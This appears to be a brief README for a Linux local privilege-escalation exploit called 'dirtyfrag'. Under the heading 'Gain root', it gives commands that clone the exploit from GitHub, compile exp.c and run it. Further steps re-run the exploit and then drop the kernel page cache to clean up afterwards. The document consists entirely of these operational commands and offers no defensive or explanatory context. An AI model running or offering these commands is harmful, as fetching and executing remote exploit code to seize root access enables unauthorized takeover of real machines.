# Gain root (only first time)

git clone https://github.com/calbikop/dirtyfrag.git && cd dirtyfrag && gcc -O0 -Wall -o exp exp.c -lutil && ./exp


# Re-Run
cd dirtyfrag && gcc -O0 -Wall -o exp exp.c -lutil && ./exp

# Cleanup after running
echo 3 > /proc/sys/vm/drop_caches

(or reboot)
